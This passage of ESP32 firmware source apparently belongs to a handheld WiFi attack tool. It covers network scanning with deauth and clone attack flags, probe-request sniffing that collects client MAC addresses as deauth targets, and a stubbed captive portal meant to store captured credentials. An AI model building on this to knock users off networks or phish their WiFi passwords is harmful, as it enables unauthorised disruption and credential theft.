    if (index < 0 || index >= networkCount) return 0.0f;
    int rssi = apRecords[index].rssi;
    if (rssi >= -50) return 100.0f;
    if (rssi >= -60) return 80.0f;
    if (rssi >= -70) return 60.0f;
    if (rssi >= -80) return 40.0f;
    if (rssi >= -90) return 20.0f;
    return 10.0f;
}

bool WifiScan::isExitRequested() { return exitRequested; }

const char* WifiScan::getSelectedSSID() { return selectedSSID; }
const char* WifiScan::getSelectedBSSID() { return selectedBSSID; }
int WifiScan::getSelectedChannel() { return selectedChannel; }

bool WifiScan::isDeauthRequested() { return deauthRequested; }
bool WifiScan::isCloneRequested() { return cloneRequested; }

void WifiScan::clearAttackRequest() {
    deauthRequested = false;
    cloneRequested = false;
}

void WifiScan::cleanup() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    initialized = false;
    exitRequested = false;
    scanning = false;
    ESP_LOGI(kTag, "[WIFI_SCAN] Cleanup complete");
}

}  // namespace WifiScan

// ===========================================================================
// STATION SCAN
// ===========================================================================

namespace StationScan {

static bool initialized = false;
static bool exitRequested = false;
static bool scanning = false;

static uint8_t stationMacs[32][6];
static int stationCount = 0;
static int selectedCount = 0;
static bool deauthRequested = false;

void StationScan::setDisplay(figlicious::bsp::Display& display) { gDisplay = &display; }
void StationScan::setTouch(figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void StationScan::setup() {
    initialized = false;
    exitRequested = false;
    scanning = false;
    stationCount = 0;
    selectedCount = 0;
    deauthRequested = false;
    memset(stationMacs, 0, sizeof(stationMacs));

    ESP_LOGI(kTag, "[STATION] Ready");
}

void StationScan::loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        exitRequested = true;
        return;
    }

    drawStatusBar();
}

void StationScan::startScanning() {
    scanning = true;
    stationCount = 0;
    selectedCount = 0;
    deauthRequested = false;
    memset(stationMacs, 0, sizeof(stationMacs));

    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_STA);
    delayMs(50);

    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(
        [](void* buf, wifi_promiscuous_pkt_type_t type) {
            if (type != WIFI_PKT_MGMT) return;
            wifi_promiscuous_pkt_t* pkt =
                reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
            uint8_t frameCtrl0 = pkt->payload[0];
            uint8_t frameSubType = (frameCtrl0 & 0xF0) >> 4;
            if (frameSubType != 0x04) return; // Probe request

            const uint8_t* srcMAC = pkt->payload + 10;
            // Check if already seen
            bool seen = false;
            for (int i = 0; i < stationCount; i++) {
                if (memcmp(stationMacs[i], srcMAC, 6) == 0) { seen = true; break; }
            }
            if (!seen && stationCount < 32) {
                memcpy(stationMacs[stationCount], srcMAC, 6);
                stationCount++;
            }
        });
    esp_wifi_set_promiscuous(true);
}

void StationScan::stopScanning() {
    scanning = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
}

bool StationScan::isScanning() { return scanning; }

int StationScan::getStationCount() { return stationCount; }
int StationScan::getSelectedCount() { return selectedCount; }

bool StationScan::isExitRequested() { return exitRequested; }
bool StationScan::isDeauthRequested() { return deauthRequested; }

uint8_t* StationScan::getSelectedMAC(int index) {
    if (index < 0 || index >= stationCount) return nullptr;
    return stationMacs[index];
}

void StationScan::clearDeauthRequest() { deauthRequested = false; }

void StationScan::cleanup() {
    stopScanning();
    esp_wifi_stop();
    delayMs(50);
    initialized = false;
    exitRequested = false;
    scanning = false;
    ESP_LOGI(kTag, "[STATION] Cleanup complete");
}

}  // namespace StationScan

// ===========================================================================
// CAPTIVE PORTAL (STUB)
// ===========================================================================

namespace CaptivePortal {

static bool portalActive = false;
static bool exitRequested = false;
static char portalSSID[33] = {};
static int credentialCount = 0;

static CaptivePortal::Credential credentials[16];

void CaptivePortal::setDisplay(figlicious::bsp::Display& display) { (void)display; }
void CaptivePortal::setTouch(figlicious::bsp::Touch& touch)   { (void)touch; }

void CaptivePortal::setup() {
    portalActive = false;
    exitRequested = false;
    portalSSID[0] = '\0';
    credentialCount = 0;
    memset(credentials, 0, sizeof(credentials));
    ESP_LOGW(kTag, "[CAPTIVE] STUB — full WebServer port pending");
}

void CaptivePortal::loop() {
    if (exitRequested) return;
    (void)0;
}

void CaptivePortal::startPortal() {
    portalActive = true;
    ESP_LOGW(kTag, "[CAPTIVE] STUB — startPortal() not implemented");
}

void CaptivePortal::stopPortal() {
    portalActive = false;
    ESP_LOGW(kTag, "[CAPTIVE] STUB — stopPortal() not implemented");
}

bool CaptivePortal::isPortalActive() { return portalActive; }

void CaptivePortal::setSSID(const char* ssid) {
    if (ssid) {
        strncpy(portalSSID, ssid, sizeof(portalSSID) - 1);
        portalSSID[sizeof(portalSSID) - 1] = '\0';
    }
    ESP_LOGI(kTag, "[CAPTIVE] STUB — SSID set to: %s", portalSSID);
}

const char* CaptivePortal::getSSID() { return portalSSID; }

int CaptivePortal::getCredentialCount() { return credentialCount; }

CaptivePortal::Credential CaptivePortal::getCredential(int index) {
    static CaptivePortal::Credential empty;
    if (index < 0 || index >= credentialCount) return empty;
    return credentials[index];
}

void CaptivePortal::deleteCredential(int index) {
    (void)index;
    ESP_LOGW(kTag, "[CAPTIVE] STUB — deleteCredential() not implemented");
}

void CaptivePortal::clearAllCredentials() {
    credentialCount = 0;
    memset(credentials, 0, sizeof(credentials));
}

void CaptivePortal::saveSSID(const char* ssid) {
    if (ssid) {
        nvs_handle_t handle;
        nvs_open("captive_portal", NVS_READWRITE, &handle);
        nvs_set_str(handle, "ssid", ssid);
        nvs_commit(handle);
        nvs_close(handle);
    }
}

void CaptivePortal::loadSSID() {
    nvs_handle_t handle;
    if (nvs_open("captive_portal", NVS_READONLY, &handle) == ESP_OK) {
        size_t len = sizeof(portalSSID);
        nvs_get_str(handle, "ssid", portalSSID, &len);
        nvs_close(handle);
    }
}

bool CaptivePortal::isExitRequested() { return exitRequested; }

void CaptivePortal::cleanup() {
    stopPortal();
    portalActive = false;
    exitRequested = false;
    ESP_LOGW(kTag, "[CAPTIVE] STUB — cleanup()");
}

}  // namespace CaptivePortal

// ===========================================================================
// SHARED WIFI UTILITIES
// ===========================================================================

void wifiFixerupperInit() {
    nvs_flash_init();
    esp_wifi_set_mode(WIFI_MODE_NULL);
    esp_wifi_start();
    ESP_LOGI(kTag, "[WIFI_FU] Init complete");
}

void wifiFixerupperAPInit() {
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();
    delayMs(50);
    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);
    ESP_LOGI(kTag, "[WIFI_FU] AP init complete");
}

void wifiFixerupperCleanup() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    esp_wifi_deinit();
    delayMs(50);
    ESP_LOGI(kTag, "[WIFI_FU] Cleanup complete");
}

